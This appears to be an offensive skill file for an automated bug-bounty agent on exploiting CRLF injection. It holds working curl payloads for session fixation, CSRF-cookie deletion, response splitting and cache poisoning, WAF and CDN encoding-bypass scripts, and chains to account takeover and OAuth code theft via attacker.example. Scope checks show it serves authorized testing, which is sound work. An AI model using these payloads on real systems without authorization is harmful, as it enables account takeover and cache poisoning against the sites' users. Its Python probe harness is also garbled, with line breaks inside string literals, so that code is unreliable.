---
name: crlf-injection
aliases: ["crlf-injection"]
category: vulnerabilities
description: Executable CRLF injection procedure - sink classification, Location and Set-Cookie injection, response splitting, encoding and edge-origin differentials, cache and cookie impact proofs, decision tree, validation, false positives, chain-to-impact, evidence bar and platform handoff.
depends_on: [header-injection]
---

# CRLF Injection

CRLF injection is where a carriage return or line feed you supplied becomes HTTP structure instead of
value. A header field is a name, a colon, a value and CRLF; a response is a status line, header lines
and a blank line. Any path writing attacker data into a header value without forbidding CR and LF lets
you end the line and start another: one extra header (cookie fixation, CORS loosening, CSP removal), a
second response on the wire (splitting, cache poisoning), or, when the same missing validation lands
elsewhere, a forged log line, an SMTP command or a filename header.

The class reduces to three legs, and every test measures one:

1. **A sink exists.** A value you control is written into a line-oriented protocol position.
2. **The bytes survive.** CR and LF, in whichever encoding the chain accepts, are still CR and LF when
   the serializer writes them.
3. **A consumer acts.** A browser, cache, proxy, mail server or log reader treats the extra line as
   protocol, or as data with authority.

Remove leg one and you have a body reflection (XSS or HTML injection, not this class). Remove leg two
and you have a framework that strips newlines: probe it, record the negative, move on. Remove leg three
and you have a curiosity: a header nobody reads is not impact. A marker in the body is not CRLF; a
marker on its own line, parsed as a header name by a client that did not ask for it, is CRLF.

## Ownership boundary

This file owns the byte sequence: CR and LF (and encodings that decode to them) arriving at a
line-oriented sink, the serializer that fails to reject them, the wire artifact that proves a second
line, and the impact on the consumer that reads it.

| Question | Owner |
|---|---|
| Which header names are trusted; Host, forwarding headers and absolute-URL generation | `host-header-injection` |
| A logged value becoming log structure: forged entries, SIEM re-parse, alert suppression, audit misattribution | `log-injection` |
| Request framing: CL.TE, TE.CL, TE.0, pause desync, HTTP/2 downgrade | `http-request-smuggling` |
| The same bytes in a mail header: SMTP command injection, recipients, SPF and DMARC bypass | `email-header-injection` |
| Cache key and cache rule divergence once a cacheable endpoint is identified | `cache-poisoning` |
| Stored or reflected markup that executes after the response is parsed | `xss` |

- A `Location` injection whose real damage is a trusted `X-Forwarded-Host` in a reset mail belongs to
  `host-header-injection`; keep the raw artifact as proof. `log-injection` owns what happens after the
  bytes reach a log line; this file owns the proof the newline survived to the log write.
- A CRLF in a request path that makes a second request appear is smuggling, with a smuggling blast
  radius; `http-request-smuggling` stop rules apply, not cache rules. `email-header-injection` depends
  on this file for the mail primitive; a cache HIT is not a CRLF finding by itself, since
  `cache-poisoning` owns unkeyed-input discovery and key normalization.

## Mechanism table

| Mechanism | The assumption that breaks | What you can see | First test |
|---|---|---|---|
| Value into `Location` | The target is a URL, so the app validates the URL, not the bytes | A `Location` value that ends and a header that starts | Test 1 |
| Value into `Set-Cookie` | Cookie attributes are positional; a newline cannot start a cookie | A second `Set-Cookie`, or an attribute you did not set | Test 2 |
| Custom correlation header | Internal IDs are trusted and never reach a parser | Your marker as its own header name | Harness |
| Header block terminated early | The serializer knows where the header block ends | `Content-Length` disagreeing with the bytes | Test 3 |
| Injected status line and length | The client or cache frames one response per request | Two status lines, or a stored body you chose | Test 3, Test 5 |
| Header-only behaviour change | Only code execution counts, so an extra header is cosmetic | Cookie stored, redirect followed, policy replaced | Test 1 |
| Two decoders disagree | Every layer between you and the sink removes CR and LF | Marker at the edge but not the origin, or the reverse | Test 4, Test 5 |
| Proxy rebuilds HTTP/1 | A parser that rebuilt the message emits valid bytes | Backend sees a header you never sent | Test 6 |
| Non-header line sink | A filename, mail field or log line is plain text | Second attachment header, SMTP command, forged log line | Test 6 |
| Version-based dismissal | The framework on the box is the patched one | A probe carrying the marker as a value, no new line | Harness |

Every row is decided by a probe. The version matrix explains a failed probe and chooses the next
encoding; it never writes off a host.

## Discovery signals

| Signal | Where to find it | Why it is vulnerable |
|---|---|---|
| Redirect parameter in `Location` | `next`, `url`, `returnTo`, `redirect_uri`, post-login handlers | Parameter concatenated into a header, no CRLF check |
| Locale or currency setter in `Set-Cookie` | `lang`, `locale`, `currency`, theme and consent endpoints | Cookie value built from the parameter with no newline check |
| Correlation ID echoed in a response header | `X-Request-Id`, `X-Correlation-Id`, `X-Trace-Id` | Internal IDs never sanitized for a header |
| User-controlled filename in `Content-Disposition` | Download and export handlers | Filename written into a quoted header value verbatim |
| API version from user input in a header | `X-API-Version`, custom routing headers | Version reflected without a character allowlist |
| Third-party appliance redirect paths | OpenVPN-AS `/__session_start__/`, Citrix `/+CSCOE+/`, F5, Fortinet, Pulse Secure | Vendor UIs skip CRLF sanitization on path segments |
| Forwarding headers reflected | `X-Forwarded-Host`, `X-Forwarded-For`, `X-Forwarded-Proto` in responses, debug pages, mail | Debug code reflects attacker-controlled proxy headers |
| Error page reflecting the path | 404 handlers that put the path in a header | Path lands in `Location` or a diagnostic header without a strip |
| Framework API migration | Ruby pitchfork with Rack 3, major upgrades | New array path skips the old string path's sanitization |
| Staging or dev CDN property | `stage-`, `dev-`, `staging.` hosts, older WAF rules | Looser config and redirect logic that reflects URL components |
| Multi-valued request header copied into a response | Cookie, `Accept-Language`, `Referer`, `Origin` echoed by debug code | Reply header built by concatenation from request parts |
| Template or config value reaching an edge feature | CDN transform rules, image resizers, worker routes | Feature concatenates user data into a header |

## Attack surface

**Sinks.** `Location` (redirects); `Set-Cookie` (preference, locale, consent, tracking setters); custom
headers carrying request ID, correlation ID, trace ID, tenant ID or API version;
`Content-Disposition: attachment; filename=<input>`; `Link` preload from user URLs; `X-Forwarded-*` on
logging and debug pages; and `Content-Type`, `Content-Security-Policy`,
`Access-Control-Allow-Origin`, `Refresh`, `X-Frame-Options` where the app derives them from request
data (uploads, CORS echo, maintenance mode, preview, export).

**Stack patterns that still bleed.** Hand-rolled redirect handlers
(`response.setHeader("Location", req.params.url)`) in Node, Go, old PHP and classic ASP; CGI and
FastCGI scripts writing headers with `printf`; older nginx (the pre-1.5.1 `$uri` class), HAProxy before
1.5.18, legacy Tomcat; Python header setters that accepted newlines before the 3.5 `http.client`
hardening; Java `HttpServletResponse.setHeader` before Tomcat 9 and Jetty strict fixes.

**Soft signals.** A reflected parameter on a raw curl line; a URL-taking route whose upstream echo
returns in a header; a multi-tier path where each layer may normalize differently.

## Probe harness

One place to look: raw response bytes, not a rendered page and not a JSON body.

```python
# /tmp/crlf/wire.py <host> <path>: exact request, raw response facts.
import socket, ssl, sys
HOST, PATH = sys.argv[1], sys.argv[2]
req = ("GET " + PATH + " HTTP/1.1
Host: " + HOST + "
User-Agent: crlf-probe
"
       "Connection: close

").encode("latin-1")
ctx = ssl.create_default_context()
with socket.create_connection((HOST, 443), timeout=15) as raw:
    with ctx.wrap_socket(raw, server_hostname=HOST) as s:
        s.sendall(req)
        wire = b""
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            wire += chunk
head = wire.split(b"

", 1)[0]
print("status lines on wire:", wire.count(b"HTTP/1.1 "))
print("marker is a header name:", b"
x-crlf-probe:" in head.lower())
print("header block:", repr(head[:800]))
```

```bash
# -g stops curl globbing; -D - prints headers, the only place the injection is visible;
# --path-as-is stops normalization on the way out.
curl -sS -D - -o /dev/null --path-as-is -g \
  "https://app.example/redir?url=https://example.com%0d%0aX-Crlf-Probe:1"
python3 /tmp/crlf/wire.py app.example "/redir?url=https://example.com%0d%0aX-Crlf-Probe:1"
```

Classify before sending another payload. Marker as its own header name: sink live, run an impact
test. Marker inside an existing value: live, use the exploit payload with the same encoding. Marker in
the body only: not this class, stop. Marker absent: rejected or encoded, Test 4 then Test 5. Edge 400:
a front-end rejected the bytes, Test 4 then Test 5 to find the layer that forwards them. Sink shapes:
redirect (value belongs in `Location`), cookie (bytes become a second cookie), echo (a diagnostic
header you fully control), download (quoted inside `Content-Disposition`, so break the quote first).

## Test 1: Location split, allowlist bypass and header-only impacts

The redirect target is the highest-yield sink: the app validates a URL prefix, then writes one header.
The same section proves the header-only impacts, which are complete findings without a split.

```bash
# Plain split: a second header after the Location value ends.
curl -sS -D - -o /dev/null --path-as-is -g \
  "https://app.example/redir?url=https://example.com%0d%0aSet-Cookie:crlf=1;%20Path=/"

# Allowlist bypass: prefix check passes on the decoded value, the tail starts a second Location.
curl -sS -D - -o /dev/null --path-as-is -g \
  "https://app.example/oauth?redirect_uri=https%3A%2F%2Fapp.example%2Fcb%0d%0aLocation%3A%20https%3A%2F%2Fattacker.example"

# OAuth state fixation on a post-login redirect.
curl -sS -D - -o /dev/null --path-as-is -g \
  "https://app.example/login?next=/%0d%0aSet-Cookie:oauth_state=attacker;%20Path=/"
python3 /tmp/crlf/wire.py app.example \
  "/oauth?redirect_uri=https%3A%2F%2Fapp.example%2Fcb%0d%0aLocation%3A%20https%3A%2F%2Fattacker.example"

# Header-only impacts (CORS, CSP, MIME confusion, Refresh, Link) follow the same shape; see the
# impact matrix below.
```

A prefix bypass needs the constrained part in front of the newline: `https://target` plus a
separator (`?`, `#`, `/`, `%09`, or userinfo `@`) plus CRLF plus the second header. A substring check
accepts the allowed host in your own URL while the browser still leaves. Send raw and decoded forms
(the check may run on either); a hostname-only check passes a path-injected CRLF; a header needs no
space after the colon; a JSON body parameter often decodes later than the query validator. Two
`Location` headers do not guarantee your host wins, so prove the followed target in a clean profile.

Proof order for a header-only claim: (1) the raw response carries the added header on its own line, in
a request a second party can be made to send; (2) the behaviour happens in a clean profile (cookie
stored, redirect followed, CSP violation gone, cross-origin read returns data, preload arrives); (3) a
control without the payload does not show it. The body-split variant
(`%0d%0a%0d%0a<script>...</script>` in a client that ignores `Content-Length`) uses the same order.

## Test 2: Set-Cookie injection

Cookie sinks are the most reliably payable header-only finding: the app writes one cookie from your
input, you write a second that changes how later requests are authenticated.

```bash
# Session fixation: the victim's browser stores a session id you chose.
curl -sS -D - -o /dev/null --path-as-is -g \
  "https://app.example/prefs?lang=en%0d%0aSet-Cookie:session=attacker_fixated;%20Path=/"

# CSRF token wipe: delete the anti-CSRF cookie, then the form check has nothing to compare.
curl -sS -D - -o /dev/null --path-as-is -g \
  "https://app.example/prefs?lang=en%0d%0aSet-Cookie:__Host-csrf=;%20Path=/;%20Max-Age=0"

# Scope widening, and a downgrade of a hardened cookie to a plain same-name one.
curl -sS -D - -o /dev/null --path-as-is -g \
  "https://app.example/prefs?lang=en%0d%0aSet-Cookie:sid=x;%20Domain=.app.example;%20Path=/;%20Secure"
curl -sS -D - -o /dev/null --path-as-is -g \
  "https://app.example/prefs?lang=en%0d%0aSet-Cookie:sid=attacker;%20Path=/"

# Storage then precedence: the jar shows storage, an explicit duplicate shows what the server reads.
curl -sS -c /tmp/crlf/jar -o /dev/null --path-as-is -g \
  "https://app.example/prefs?lang=en%0d%0aSet-Cookie:sid=attacker;%20Path=/;%20Domain=.app.example"
cat /tmp/crlf/jar
curl -sS -b "sid=legit; sid=attacker" -D - -o /tmp/crlf/acct.body "https://app.example/account"
grep -ia "attacker\|legit" /tmp/crlf/acct.body || echo "no identity marker in body"
```

Impact stories, strongest first: (1) the victim visits the URL, stores the fixated id, and you,
already holding it, are authenticated as the victim after the victim logs in; (2) the CSRF cookie is
deleted and a state-changing request that was rejected now succeeds; (3) a narrowed `Path` shadows the
app cookie because both are sent and server precedence decides; (4) a `Domain=.registrable` cookie
reaches sibling subdomains and, with script execution there, becomes session control across the estate.
Storage alone is not takeover: the chain is storage plus victim login plus your replay.

## Test 3: Response splitting

Splitting means the bytes after your newline end the header block, so what follows is body or a second
response. It needs an app that writes your value into a header and then more headers or a body, or an
injected `Content-Length` that makes the client hand later bytes back as a second response.

```bash
curl -sS -D /tmp/crlf/split.hdr -o /tmp/crlf/split.bin --raw --path-as-is -g \
  "https://app.example/go?u=https%3A%2F%2Fa.example%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2018%0d%0a%0d%0a%3Ch1%3Esplit%3C%2Fh1%3E"
grep -ac "HTTP/1.1" /tmp/crlf/split.bin /tmp/crlf/split.hdr
python3 /tmp/crlf/wire.py app.example \
  "/go?u=https%3A%2F%2Fa.example%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Length:%2018%0d%0a%0d%0a%3Ch1%3Esplit%3C%2Fh1%3E"
```

The curl header dump stops at the first blank line and can hide the injected status line; use the wire
helper when the count matters. Two status lines plus a body marker is the root cause artifact. Splitting
alone is a wire curiosity: do not report it as impact for a cacheable URL without the cache behaviour
from Test 5.

## Test 4: Encoding exhaustion ladder

Filters usually match one encoding of CRLF. Walk the ladder on one sink, one variable per request, and
record which encoding produced the newline. Stop at the first success.

```python
# /tmp/crlf/ladder.py <host> <base-without-payload>: which encoding becomes a newline here?
import http.client, ssl, sys
HOST, BASE = sys.argv[1], sys.argv[2]
ENCODINGS = [("%0d%0a", "canonical"), ("%0D%0A", "uppercase"), ("%0a", "lf-only"),
             ("%0d", "cr-only"), ("%250d%250a", "double"), ("%00%0d%0a", "null-prefix"),
             ("%0d%20%0a", "space-pad"), ("%09%0d%0a", "tab-prefix"), ("%0a%20", "fold"),
             ("%E5%98%8A%E5%98%8D", "unicode"), ("%c0%8d%c0%8a", "overlong")]
ctx = ssl.create_default_context()
for enc, name in ENCODINGS:
    conn = http.client.HTTPSConnection(HOST, 443, context=ctx, timeout=15)
    conn.putrequest("GET", BASE + enc + "X-Crlf-Probe:1", skip_accept_encoding=True)
    conn.putheader("User-Agent", "crlf-ladder")
    conn.endheaders()
    resp = conn.getresponse()
    resp.read(4096)
    names = [n.lower() for n, _ in resp.getheaders()]
    values = " ".join(v.lower() for _, v in resp.getheaders())
    print(name, resp.status, any(n.startswith("x-crlf-probe") for n in names),
          "x-crlf-probe" in values)
    conn.close()
```

A WAF 400 on `%0d%0a` proves nothing about the origin, so keep going. `%0a` alone is the highest-
frequency success because many stacks treat LF as a record separator. Double encoding wins where a
proxy decodes once and the app decodes again; Unicode and overlong forms win on a stack with a
Latin-1 normalizer after an ASCII filter. Record status, encoding and whether the marker became a
name; that table is the negative artifact.

## Test 5: Edge-origin differential and cache confirmation

The most durable impact lives where two parsers disagree: an edge that strips bytes the origin honours,
or an origin that emits bytes the edge stores.

```bash
# One unique key per probe, so a shared key is never poisoned.
curl -sS -D /tmp/crlf/e1.hdr -o /dev/null --path-as-is -g \
  "https://app.example/redir?crlfprobe=1&url=https://example.com%0d%0aX-Crlf-Probe:1"
grep -ai "server\|via\|x-cache\|cf-cache\|x-served-by\|age\|x-crlf" /tmp/crlf/e1.hdr

# Clean fetch of the same key without the payload: did a stored copy keep the header?
curl -sS -D /tmp/crlf/e2.hdr -o /dev/null "https://app.example/redir?crlfprobe=1"
grep -ai "x-crlf\|x-cache\|cf-cache\|age" /tmp/crlf/e2.hdr || echo "no marker on the clean read"
python3 /tmp/crlf/wire.py app.example "/redir?crlfprobe=1"
```

Name the layers from observed headers: `Server`, `Via`, `X-Served-By`, `X-Cache`, `CF-Cache-Status`,
`Age`, `X-Varnish`, `X-Powered-By`. Growing `Age` plus the marker on the clean read is a stored copy
carrying your header; a clean read without the marker is a header injection that did not cache.

Edge paths when plain probes strip the bytes: a transform or rewrite rule concatenating a request
value into a response header (Cloudflare Transform Rules, Fastly VCL, Lambda@Edge, Akamai rules), where
the edge decodes a hex escape after validation; an origin that does not re-validate forwarded headers
behind a cache storing origin responses verbatim (CloudFront and Azure CDN cache origin bytes, so
origin-side injection survives the TTL); a WAF inspecting the query but not the encoded path. Prove the
class on your own buster; touch a victim path only when cache testing is allowed and the TTL can be
bounded.

## Test 6: Request-side and non-header sinks

Same primitive elsewhere. Framing is owned by `http-request-smuggling` with a shared-connection blast
radius; the probe exists to avoid mistaking a proxy that rebuilds HTTP/1 for a response-side CRLF.

```bash
# Does the proxy forward a raw CRLF in a request header, or re-frame it?
printf 'GET / HTTP/1.1\r\nHost: app.example\r\nX-Inject: 1\r\nConnection: close\r\n\r\n' | nc -w 10 app.example 80

# WebSocket upgrade: protocol and extension values use a different parser.
curl -sS -D - -o /dev/null --http1.1 -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Sec-WebSocket-Protocol: chat%0d%0aX-Crlf-Probe:1" "https://app.example/ws"

# Path-segment appliance redirect when the query is filtered.
curl -sS -D - -o /dev/null --path-as-is -g "https://app.example/__session_start__/x%0d%0aX-Crlf-Probe:1"
```

Stop rules: one probe per header position, no second request on a possibly shared connection, and hand
a suspected desync to `http-request-smuggling` (it covers CONNECT and h2-to-h1 downgrade). Non-header
sinks keep these claims: a newline in `User-Agent` forges an access-log line that a SIEM parses as a
separate event and that an LFI can execute when the log is included; a forged admin action line
misattributes an action; a forged alert entry hides attacks; injected status codes or latencies create
alerting blind spots (owner `log-injection`). A CRLF in `To`, `CC`, `Subject` or `Reply-To` is an SMTP
command separator, and an RFC quoted local part survives domain-only validators (owner
`email-header-injection`). OpenVPN-AS, Citrix `/+CSCOE+/`, F5, Fortinet and Pulse Secure have all
carried path-segment CRLF.

## Encoding exhaustion matrix

| Encoding | Payload | When it works |
|---|---|---|
| Canonical CRLF | `%0d%0a` | First test on unpatched stacks |
| Uppercase hex | `%0D%0A` | Filters matching only lowercase |
| LF only | `%0a` | Most stacks treat LF as end of line without CR; highest hit rate |
| CR only | `%0d` | IIS, old ASP, some custom parsers |
| Double encode | `%250d%250a` | Proxy decodes once, app decodes again; common on multi-tier |
| Unicode CRLF class | `%E5%98%8A%E5%98%8D` | Filter sees non-ASCII; the sink normalizes it to CRLF |
| Overlong UTF-8 | `%c0%8d%c0%8a` | Legacy C decoders accept 2-byte encodings of single-byte characters |
| JSON string escape | `\r\n` inside a JSON body | JSON-parsed input reaches a header sink without re-encoding |
| Null plus CRLF | `%00%0d%0a` | Null short-circuits a C-string length check, CRLF survives |
| Space padded | `%0d%20%0a` | Evades a regex on `%0d%0a`; some parsers strip the space |
| Tab prefix | `%09%0d%0a` | Evades a regex anchored at the start; parsers ignore the tab |
| HTML entity | `&#13;&#10;` | HTML-decoded contexts that decode entities before the header write |
| Header folding | `%0a%20` | Obsolete HTTP/1 folding; some middleware unfolds it into a new header |
| Hex in a transform | `\x0d\x0a` in a CDN rewrite expression | The edge decodes the escape after its own validation |

## CDN and proxy differential matrix

| CDN or proxy | CRLF handling | Exploitation opportunity |
|---|---|---|
| Cloudflare | Strips CRLF in most request paths; Transform Rules `concat()` with hex escapes can bypass | Test the transform path when rules build headers or redirects |
| Fastly, Varnish | Custom VCL may not sanitize; backend response CRLF cached as-is | Poison via an origin split; the cache stores the first response |
| Akamai | Edge sanitizes request headers; origin headers pass to the cache | Inject at origin; the POP cache stores the split response |
| AWS CloudFront | Strips most control characters in requests; caches origin responses verbatim | Origin-side CRLF poisons the cache for a TTL |
| Azure CDN | Strips CRLF in the request path; does not re-validate origin headers | Origin-side injection caches through, as with CloudFront |
| nginx | `$uri` injectable before 1.5.1; modern strips in `proxy_pass` but not every rewrite context | Test `$uri` and `$request_uri` in rewrite and return rules |
| HAProxy | Before 1.5.18 allowed CRLF in `http-request set-header`; modern strict | Confirm version via `Server`; old builds remain deployed |
| Apache | mod_userdir CVE-2016-4975; modern `ap_escape_html` strips headers | Third-party modules and custom mod_rewrite rules may pass values |
| Envoy | Strict header validation by default; rejects CRLF | Low value unless a custom Lua or Wasm filter skips validation |
| Traefik | Passes backend response headers through without re-sanitization | Origin-side CRLF reaches the client unchanged |

## Header injection impact matrix

| Header | Injection impact | Severity |
|---|---|---|
| `Set-Cookie` | Session fixation, CSRF token wipe, cookie scoping via `Domain` | High |
| `Location` | Open redirect, OAuth code theft, allowlist bypass via a second Location | High |
| `Access-Control-Allow-Origin` | CORS bypass leading to a cross-origin read with credentials | High |
| `Content-Security-Policy` | Policy removal that unblocks a neutralized body XSS | High |
| `X-XSS-Protection: 0` | Disables the legacy browser XSS filter for a follow-up payload | Medium |
| `Content-Type` | MIME confusion: `text/html` on a JSON or text endpoint enables XSS | Medium |
| `Refresh` | Client-side redirect (`0; url=https://attacker.example`) without script | Medium |
| `Link` | Preload injection that forces the browser to fetch an attacker resource | Medium |
| `X-Frame-Options` | Removed or emptied clickjacking protection | Medium |
| `Transfer-Encoding` | Request smuggling crossover when injected on the request side | Critical |

## Framework vulnerability status

| Framework | Patched version | Status | Note |
|---|---|---|---|
| Node.js | v4.6.0 and later (2016) | Patched | `http.ServerResponse` rejects CRLF values; old LTS remains in production |
| Python stdlib | 3.5 and later (2015) | Patched | `http.client` raises on CRLF; third-party clients and servers differ |
| Go `net/http` | 1.11 and later (2018) | Patched | `Header.Set` rejects newlines; pre-1.11 silently allowed them |
| Ruby `net/http` | 2.5 and later | Patched | Client-side injection fixed; server side depends on the app server |
| PHP | 5.4.38, 5.5.22, 5.6.6 and later | Patched | `header()` rejects CRLF; raw socket or stream writers can bypass |
| Java Tomcat | 9.0 and later, strict mode | Patched | Strict rejects; permissive mode (default before 9) allows |
| Java Jetty | 9.4.11 and later | Patched | Rejects CRLF in response headers |
| .NET, ASP.NET | Core 2.0 and later | Patched | Kestrel rejects; IIS in-process hosting may differ |
| Rust hyper | All versions | Safe | The type system prevents CRLF in header values at compile time |
| Ruby pitchfork with Rack 3 | Fixed after the public report | Was vulnerable | The Rack 3 array path skipped the Rack 2 string sanitization |

## Decision tree

```
Start: a parameter appears in a response header or a raw response line you do not control.
|
+- Reflection in the BODY only (HTML, JSON, script)? -> Not this class. Stop; XSS owns it.
|
+- Marker appears as its own header NAME in the raw response?
|   +- No, value present -> bytes stripped or encoded at this layer.
|   |   +- Encoding ladder (Test 4); one success ends the branch.
|   |   +- Still no -> Test 5: which layer strips, which forwards?
|   |   +- Nothing survives -> record the negative with the encoding table and stop.
|   +- Yes -> sink live. Which sink?
|       +- Location or redirect -> Test 1: split, allowlist bypass, header-only impacts.
|       +- Set-Cookie -> Test 2: fixation, CSRF wipe, scope, precedence.
|       +- Content-Disposition filename -> break the quote, then inject.
|       +- X-* echo -> Test 1: CORS, CSP, Content-Type, Refresh, Link, X-Frame-Options.
|       +- No consumer acts -> URL deliverable to a victim? No: informational, stop.
|           Yes: prove one behaviour in a clean profile, then report.
|
+- Two status lines or a forged body? -> Test 3 root cause. Then Test 5: does a shared
|  consumer store or forward it?
|   +- Cache HIT on a clean fetch -> poison finding; blast radius to cache-poisoning.
|   +- No cache, no second party -> wire artifact, not impact. Record and stop.
|
+- Only sink is a log line, mail field, filename, or path segment? -> Keep the byte proof;
   hand the class to log-injection, email-header-injection, or the vendor-path catalogue.
```

## Validation

1. The raw response shows the injected header on its own line, not as a continuation of another header
   and not as a string inside the body.
2. For splitting: two `HTTP/1.1` status lines on the wire, or a cache HIT on a clean fetch returning
   the injected body.
3. For `Set-Cookie` injection: the client stored the cookie under the target origin in a clean profile,
   plus a second request where the server acted on it.
4. For a header-only claim: the client behaviour is observed, and a control request without the payload
   does not show it.
5. Repeat in a clean session with a fresh jar to rule out reflection from your own fixed state.
6. Name the layer that added or forwarded the bytes (`Server`, `Via`, `X-Served-By`, `Age`, `X-Cache`),
   because the fix lands there.

## False positives

- Reflection into the body only: XSS or HTML injection, not CRLF, even when the parameter also appears
  in a header.
- The framework strips CRLF before setting the header: the probe shows a literal escape or no newline,
  so it is not reportable. Record the negative.
- A WAF returns 400 on the canonical encoding before the origin sees it: not vulnerable unless an
  encoding from the ladder slips past.
- The response shows a literal backslash-r backslash-n in the header value: the stack escaped it.
- An added header no consumer acts on: cosmetic headers on a URL only you can fetch are not impact.
- Logs only: informational unless a downstream reader acts on it; hand it to `log-injection`.
- "Requires the victim to click a link" is the normal delivery model, not a weakness; preempt it with a
  second-visitor proof in a clean profile.
- The version matrix says the stack is patched, so the bug is impossible. Version is a hypothesis;
  vendors backport, and hand-rolled handlers ignore framework policy.

## Chain to impact

| Chain | What it needs | Impact |
|---|---|---|
| Set-Cookie then fixation then ATO | Victim visits the URL, stores your id, then authenticates | You are authenticated as the victim with the id you already hold |
| Splitting then cache poisoning then stored XSS | A cacheable URL on a shared key and a second visitor | Attacker markup served to every user of that key until the TTL ends |
| ACAO then cross-origin read | Victim-scoped data, your origin allowed with credentials | Victim data read from your page without a script on the target |
| CSP removal then reflected XSS | A body XSS already neutralized by the policy | The neutralized XSS executes because the policy is gone |
| Location override then OAuth code theft | A callback handler that validates before splitting | The authorization code leaves for your host |
| Forwarded host then reset poisoning | Reset mail templating trusts the forwarded host | The reset link points at your host and the token arrives to you |
| Content-Disposition then attachment confusion | A gateway or download UI trusts the second header | A second attachment header or a spoofed extension |

The chain table is the impact section: the impact is whichever row you can finish, and a row without its
needs met is not a finding.

## Evidence bar

| Claim | Minimum evidence | Reject when |
|---|---|---|
| Header injection exists | Raw response with the injected header as a name on its own line; request line and status shown | Marker only in a rendered page, or only inside another value |
| The newline survived the encoder | The marker as a name, with the encoding recorded | Marker is a literal escape, or absent from the raw bytes |
| A client acted on it | Cookie stored, redirect followed, policy replaced or cross-origin read returns data, in a clean profile | Header present but no behaviour changes |
| Response splitting | Two status lines on the wire, or a stored body you chose | One status line and a merely odd header |
| Cache poisoning | Poison request, clean fetch of the same key, marker present, cache status quoted, TTL bounded | Clean fetch without the marker, or only your own buster |
| Second party affected | Victim-path artifact, or a second profile plus a named delivery vector | Only your session with your own fixed state |
| Request-side framing | Deterministic backend observation, stated blast radius, smuggling stop rules followed | One ambiguous response, or a possibly desynced shared connection |

## Platform execution path

1. `chain-building` with `vulnclass="crlf-injection"` for the chain skeleton and proof bar.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm host and class are in
   scope and payable; `action="detail"` when severity is contested or header issues are capped.
3. `traffic_search` with `host` and `body_contains` (marker, `Set-Cookie`, the parameter) to find a
   captured probe; `traffic_get` with the row `id`; `traffic_blob` with the `hash` for oversized
   bodies. Reuse before re-sending.
4. `obsidra_test_account` for a second identity: `action="plan"` with `host` or `signup_url` makes no
   requests; `action="register"` with `max_accounts=2` creates victim-side and attacker-side accounts;
   `action="lease"` with `owner` and `slots` reserves them; `release_lease` closes the loop. Secrets
   stay hidden unless `reveal=true`.
5. `browser_session`: `action="open"` for a clean profile, `action="navigate"` to the crafted URL,
   `action="checkpoint"` and `action="screenshot"` for the cookie store, CSP console or redirect,
   `action="har"` when edge versus origin provenance matters, `action="close"` at the end.
6. `oob_create` only when the proof is blind: read `configured`, embed `url` or `token.host_hint`, then
   `oob_hits` with `token`, `after_id` and `wait_seconds`; quote `remote_addr`, `user_agent`, path.
7. `record_fact` once per host and sink: `summary` the classification, `detail` the sink, encoding,
   consumer and layer behaviour, `evidence` one line, `confidence` `observed` or `inferred`.
8. `report_finding` with `vulnclass="crlf-injection"`, `name` a title within 96 characters, `severity`,
   `summary`, `evidence` (raw header line, split status lines, or cache HIT with clean read),
   `description` root cause, `impact` who receives the bytes, `remediation` (reject CR and LF at the
   serializer), `asset_ids`, `intent_id`, `traffic_refs` roles `baseline` and `proof`.
9. `bind_finding_traffic` with the standalone `finding_id` and verified refs; then
   `get_finding_traffic` and `update_finding_report` with the `evidence_version` you read.
10. `honeypot_check` before a cache sweep; `set_finding_triage` when header issues are classified
    differently; `prove_goal` or `goal_met` only when a second party receives the bytes.

## Bypass techniques

**Encoding variants.** `%0d%0a` canonical, `%0D%0A` uppercase, `%0a` alone, `%0d` alone (IIS, old
ASP), `%250d%250a` double encode, `%E5%98%8A%E5%98%8D` (Unicode CRLF class: filter sees non-ASCII,
sink lowers it), `%c0%8d%c0%8a` (overlong UTF-8 for legacy C decoders), a literal CRLF in a JSON
string, `%00%0d%0a` where a null short-circuits a length check, and a tab or space before the payload
(`%20%09`) to evade a regex anchored on the colon.

**Transport-level.** HTTP/2 to HTTP/1.1 downgrade: a CRLF in a pseudo-header value can be rewritten
into two HTTP/1 headers (same principle, smuggling class). HTTP/1.1 chunk extension `;x=` followed by
CRLF and a header name. Odd header placement: `Cookie`, `Referer` and custom headers are reflected by
more code paths than `Location`.

**Parser differentials.** The CDN strips CRLF and the origin does not, so the payload arrives intact;
the origin strips on `Location` but not on custom `X-*` headers; Go `http.Header.Set` before 1.11 and
old Node releases allowed newlines.

**Case and delimiter tricks.** `%0a%20Set-Cookie:...` with a leading space is obsolete folding some
middleware unfolds into a new header. A null plus CRLF short-circuits a length check. A quoted local
part in a mail field keeps an address validator happy while carrying the injection.

## Corpus basis

The corpus has no record whose class is CRLF injection. That is a coverage fact, not a reason to invent
one; each mechanism transfers from a record that establishes the same primitive elsewhere.

| Id | What it establishes here |
|---|---|
| `vendor-001` | Cache key and rule are computed by a different URL parser than the origin's router; delimiters are implementation-defined. Basis of Test 5. |
| `synack-024` | Filters block members of a class, not the class, and a cache serves any reflected part outside its key. Basis of the encoding ladder. |
| `vendor-028` | Three independent defects on a CDN feature running on the customer hostname, plus a policy header removed via cached headers. Basis of Test 5 and header-only impact. |
| `synack-057` | A server-side regex validated structure and never inspected sub-syntax. Basis of Test 1 allowlist bypass. |
| `synack-010` | Encoding depth and anchoring decide which decoder sees the payload, including double-encoded separators. Basis of the double-encode and overlong rows. |
| `given-004` | The code that decides whether to trust a value must handle it, so a rejection can still be a side effect. Basis of Test 6 and of not treating your own 400 as proof. |
| `vendor-011` | A parent-domain cookie from an attacker-influenced subdomain, with both sent and server precedence deciding. Basis of Test 2 scope and precedence. |
| `synack-063` | Cookie scope is the escalation primitive: a domain-wide cookie reaches every subdomain. Basis of the `Domain` row and the chain table. |
| `vendor-026` | "Probably not exploitable" is a bet on validation cost, not a verdict. Basis of the evidence bar. |
| `vendor-004` | Parser and semantic ambiguity dominates; a researcher judged a framing class unexploitable and was wrong. Basis of the rule that the version matrix never replaces a probe. |

## Pro tips

1. Always test `%0a` alone: it works on more stacks than `%0d%0a`, and `curl -i --path-as-is -g` keeps
   normalizers from stripping the payload before it leaves your machine.
